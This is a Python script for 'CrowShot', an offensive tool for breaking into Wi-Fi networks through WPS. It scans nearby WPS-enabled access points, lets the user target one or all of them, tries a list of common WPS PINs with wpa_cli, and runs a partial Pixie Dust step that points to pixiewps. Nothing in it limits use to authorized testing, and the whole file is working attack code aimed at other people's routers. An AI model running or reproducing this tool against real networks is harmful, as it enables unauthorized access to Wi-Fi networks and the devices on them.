#!/usr/bin/env python3
# CrowShot - WPS Pixie Dust & Brute Force Tool
# Compatible: Rooted Android (Termux) + Linux
# No monitor mode required (uses wpa_supplicant)

import argparse
import subprocess
import sys
import os
import re
import time
import json
from datetime import datetime

BANNER = r"""
   ______                 _____ __          __ 
  / ____/________  _    / ___// /_  ____  / /_
 / /   / ___/ __ \| | /| / _ \/ __ \/ __ \/ __/
/ /___/ /  / /_/ /| |/ |/  __/ / / / /_/ / /_  
\____/_/   \____/ |__/|_|\___/_/ /_/\____/\__/  
                                                
  WPS Pixie Dust + Online Brute  |  v1.0
  No monitor mode needed
"""

class CrowShot:
    def __init__(self, interface, bssid=None, pixie=False, brute=False, 
                 force=False, write=False, delay=1, verbose=False):
        self.iface = interface
        self.bssid = bssid
        self.pixie = pixie
        self.brute = brute
        self.force = force
        self.write = write
        self.delay = delay
        self.verbose = verbose
        self.results = []

    def run_cmd(self, cmd, timeout=30):
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, 
                                    text=True, timeout=timeout)
            return result.stdout + result.stderr
        except subprocess.TimeoutExpired:
            return ""
        except Exception as e:
            return str(e)

    def check_root(self):
        if os.geteuid() != 0:
            print("[-] Root required. Run with sudo / tsu")
            sys.exit(1)

    def check_iface(self):
        out = self.run_cmd(f"iw dev {self.iface} info")
        if "No such device" in out or "Interface doesn't exist" in out:
            print(f"[-] Interface {self.iface} not found")
            print("[*] Available interfaces:")
            print(self.run_cmd("iw dev"))
            sys.exit(1)
        print(f"[+] Interface: {self.iface}")

    def scan_networks(self):
        print("[*] Scanning for WPS-enabled networks...")
        self.run_cmd(f"ip link set {self.iface} up")
        time.sleep(1)
        
        scan = self.run_cmd(f"iw dev {self.iface} scan", timeout=20)
        
        networks = []
        current = {}
        for line in scan.splitlines():
            line = line.strip()
            if line.startswith("BSS "):
                if current.get("bssid"):
                    networks.append(current)
                current = {"bssid": line.split()[1].split("(")[0]}
            elif "SSID:" in line:
                current["ssid"] = line.split("SSID:")[1].strip()
            elif "WPS:" in line:
                current["wps"] = True
            elif "signal:" in line:
                try:
                    current["signal"] = int(line.split("signal:")[1].split()[0])
                except:
                    current["signal"] = -100
        
        if current.get("bssid"):
            networks.append(current)
        
        wps_nets = [n for n in networks if n.get("wps")]
        wps_nets.sort(key=lambda x: x.get("signal", -100), reverse=True)
        
        if not wps_nets:
            print("[-] No WPS networks found")
            return []
        
        print(f"\n[+] Found {len(wps_nets)} WPS networks:\n")
        print(f"{'#':<4} {'BSSID':<18} {'Signal':<8} {'SSID'}")
        print("-" * 55)
        for i, n in enumerate(wps_nets, 1):
            sig = n.get("signal", "?")
            ssid = n.get("ssid", "<hidden>")
            print(f"{i:<4} {n['bssid']:<18} {sig:<8} {ssid}")
        
        return wps_nets

    def attack_pixie(self, bssid, ssid=""):
        print(f"\n[*] Pixie Dust attack → {bssid} ({ssid})")
        
        cmd = f"timeout 60 wpa_cli -i {self.iface} wps_reg {bssid} 12345670"
        out = self.run_cmd(cmd, timeout=70)
        
        if self.verbose:
            print(out)
        
        if self.run_cmd("which pixiewps"):
            print("[*] pixiewps found — running offline solver...")
            print("[!] Full offline solve requires captured M1-M3 values.")
            print("    Use: pixiewps -e <PKe> -r <PKr> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce>")
        else:
            print("[!] pixiewps binary not found.")
            print("    Install: pkg install pixiewps   (Termux)")
            print("    or build from https://github.com/wiire-a/pixiewps")
        
        print("[*] Attempt finished. Check output above for PIN / PSK.")

    def attack_brute(self, bssid, ssid=""):
        print(f"\n[*] Online brute force → {bssid} ({ssid})")
        print("[*] This is slow. Starting common PIN list...")
        
        pins = [
            "12345670", "00000000", "01234567", "11111111",
            "22222222", "33333333", "44444444", "55555555",
            "66666666", "77777777", "88888888", "99999999",
            "12345678", "87654321", "11223344", "44332211"
        ]
        
        for pin in pins:
            print(f"  Trying PIN: {pin}", end="\r")
            cmd = f"timeout 15 wpa_cli -i {self.iface} wps_reg {bssid} {pin}"
            out = self.run_cmd(cmd, timeout=20)
            if "WPS-SUCCESS" in out or "CTRL-EVENT-CONNECTED" in out:
                print(f"\n[+] SUCCESS! PIN: {pin}")
                self.results.append({"bssid": bssid, "ssid": ssid, "pin": pin})
                return True
            time.sleep(self.delay)
        
        print("\n[-] Common PINs failed. Full 8-digit brute is very slow.")
        return False

    def save_results(self):
        if not self.results:
            return
        fname = f"crowshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(fname, "w") as f:
            json.dump(self.results, f, indent=2)
        print(f"[+] Results saved → {fname}")

    def run(self):
        print(BANNER)
        self.check_root()
        self.check_iface()
        
        if self.bssid:
            targets = [{"bssid": self.bssid, "ssid": "manual"}]
        else:
            targets = self.scan_networks()
            if not targets:
                return
            try:
                choice = input("\n[?] Select target number (or Enter for all): ").strip()
                if choice:
                    idx = int(choice) - 1
                    targets = [targets[idx]]
            except:
                print("[-] Invalid choice")
                return
        
        for t in targets:
            bssid = t["bssid"]
            ssid = t.get("ssid", "")
            
            if self.pixie:
                self.attack_pixie(bssid, ssid)
            elif self.brute:
                self.attack_brute(bssid, ssid)
            else:
                self.attack_pixie(bssid, ssid)
            
            time.sleep(1)
        
        if self.write:
            self.save_results()
        
        print("\n[*] Done.")


def main():
    parser = argparse.ArgumentParser(description="CrowShot - WPS Pixie Dust Tool")
    parser.add_argument("-i", "--interface", required=True, help="Wireless interface (wlan0)")
    parser.add_argument("-b", "--bssid", help="Target BSSID")
    parser.add_argument("-K", "--pixie-dust", action="store_true", help="Pixie Dust attack")
    parser.add_argument("-B", "--bruteforce", action="store_true", help="Online brute force")
    parser.add_argument("-F", "--force", action="store_true", help="Force full range")
    parser.add_argument("-w", "--write", action="store_true", help="Save results to file")
    parser.add_argument("-d", "--delay", type=float, default=1.0, help="Delay between attempts")
    parser.add_argument("-v", "--verbose", action="store_true", help="Verbose output")
    
    args = parser.parse_args()
    
    tool = CrowShot(
        interface=args.interface,
        bssid=args.bssid,
        pixie=args.pixie_dust,
        brute=args.bruteforce,
        force=args.force,
        write=args.write,
        delay=args.delay,
        verbose=args.verbose
    )
    tool.run()


if __name__ == "__main__":
    main()
